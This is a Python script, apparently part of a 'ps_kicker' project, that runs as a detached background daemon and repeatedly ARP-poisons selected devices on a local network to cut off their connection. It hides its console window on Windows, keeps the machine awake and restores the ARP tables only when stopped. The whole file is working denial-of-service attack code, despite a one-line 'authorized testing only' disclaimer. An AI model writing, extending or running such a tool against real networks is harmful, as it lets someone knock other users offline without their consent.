#!/usr/bin/env python3
"""Background drop daemon (authorized network testing only).
Keeps ARP-dropping selected devices after the terminal/GUI closes, until stopped.

Usage:
  python dropd.py start <network_cidr> <gateway_ip> <target_ip> [target_ip ...]
  python dropd.py stop
  python dropd.py status

Notes:
  - 'start' detaches and returns; the worker runs in the background.
  - It requests the OS stay awake (no idle sleep) while active. Closing a laptop
    lid still sleeps Windows unless you set the lid action to "Do nothing"
    (see the powercfg steps in the project notes).
"""
import os
import sys
import json
import time
import subprocess

import ps_kicker as core

_DIR = os.path.dirname(os.path.abspath(__file__))
STATE = os.path.join(_DIR, "dropd.state")
STOPFLAG = os.path.join(_DIR, "dropd.stop")
LOGFILE = os.path.join(_DIR, "dropd.log")


def _keep_awake(on: bool):
    if not sys.platform.startswith("win"):
        return
    import ctypes
    ES_CONTINUOUS = 0x80000000
    ES_SYSTEM_REQUIRED = 0x00000001
    flags = ES_CONTINUOUS | (ES_SYSTEM_REQUIRED if on else 0)
    ctypes.windll.kernel32.SetThreadExecutionState(flags)


def _spawn(cidr: str, gateway_ip: str, ips: list[str]) -> int:
    if os.path.exists(STATE):
        print("[-] A drop daemon is already running. Run 'stop' first.")
        return 1
    exe = sys.executable
    kwargs = {"close_fds": True, "stdin": subprocess.DEVNULL}
    if sys.platform.startswith("win"):
        pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
        if os.path.exists(pyw):
            exe = pyw
        kwargs["creationflags"] = 0x00000008 | 0x00000200
    else:
        kwargs["start_new_session"] = True
    log = open(LOGFILE, "a")
    subprocess.Popen([exe, os.path.abspath(__file__), "_worker", cidr, gateway_ip, *ips],
                     stdout=log, stderr=log, **kwargs)
    print(f"[*] Drop daemon started in background — dropping {len(ips)} device(s).")
    print(f"[*] Log:    {LOGFILE}")
    print(f"[*] Status: python dropd.py status")
    print(f"[*] Stop:   python dropd.py stop")
    return 0


def _worker(cidr: str, gateway_ip: str, ips: list[str]):
    gw_mac = core.resolve_mac(gateway_ip)
    if not gw_mac:
        print("[-] Cannot resolve gateway MAC. Exiting.")
        return
    targets = []
    for ip in ips:
        mac = core.resolve_mac(ip)
        if mac:
            targets.append({"ip": ip, "mac": mac})
        else:
            print(f"[-] Could not resolve MAC for {ip}, skipping.")
    if not targets:
        print("[-] No resolvable targets. Exiting.")
        return

    if os.path.exists(STOPFLAG):
        os.remove(STOPFLAG)
    with open(STATE, "w") as f:
        json.dump({"pid": os.getpid(), "gateway": gateway_ip, "targets": targets}, f)

    print(f"[*] Dropping {len(targets)} device(s) via gateway {gateway_ip} ({gw_mac}).")
    _keep_awake(True)
    rounds = 0
    try:
        while not os.path.exists(STOPFLAG):
            for t in targets:
                try:
                    core._poison(t["ip"], t["mac"], gateway_ip, gw_mac)
                except Exception:
                    pass
            rounds += 1
            if rounds % 20 == 0:
                print(f"[*] {rounds} rounds sent, still dropping {len(targets)} device(s).")
            time.sleep(core.POISON_INTERVAL)
    finally:
        for t in targets:
            try:
                core._restore(t["ip"], t["mac"], gateway_ip, gw_mac)
            except Exception:
                pass
        _keep_awake(False)
        for p in (STATE, STOPFLAG):
            if os.path.exists(p):
                try:
                    os.remove(p)
                except Exception:
                    pass
        print("[*] Stopped. ARP tables restored.")


def _stop() -> int:
    if not os.path.exists(STATE):
        print("[-] No drop daemon is running.")
        return 1
    open(STOPFLAG, "w").close()
    print("[*] Stop signal sent. Daemon will restore ARP and exit within ~1s.")
    return 0


def _status() -> int:
    if not os.path.exists(STATE):
        print("[-] Not running.")
        return 1
    with open(STATE) as f:
        s = json.load(f)
    print(f"[*] Running (pid {s['pid']}), gateway {s['gateway']}, dropping:")
    for t in s["targets"]:
        print(f"      {t['ip']}  {t['mac']}")
    return 0


def main(argv: list[str]) -> int:
    if len(argv) < 2:
        print(__doc__)
        return 1
    cmd = argv[1]
    if cmd == "start":
        if len(argv) < 5:
            print("Usage: python dropd.py start <network_cidr> <gateway_ip> <target_ip> [target_ip ...]")
            return 1
        try:
            core.validate_cidr(argv[2])
            core.validate_ip(argv[3])
            for ip in argv[4:]:
                core.validate_ip(ip)
        except ValueError as e:
            print(f"[-] Invalid input: {e}")
            return 1
        return _spawn(argv[2], argv[3], argv[4:])
    if cmd == "_worker":
        _worker(argv[2], argv[3], argv[4:])
        return 0
    if cmd == "stop":
        return _stop()
    if cmd == "status":
        return _status()
    print("commands: start | stop | status")
    return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
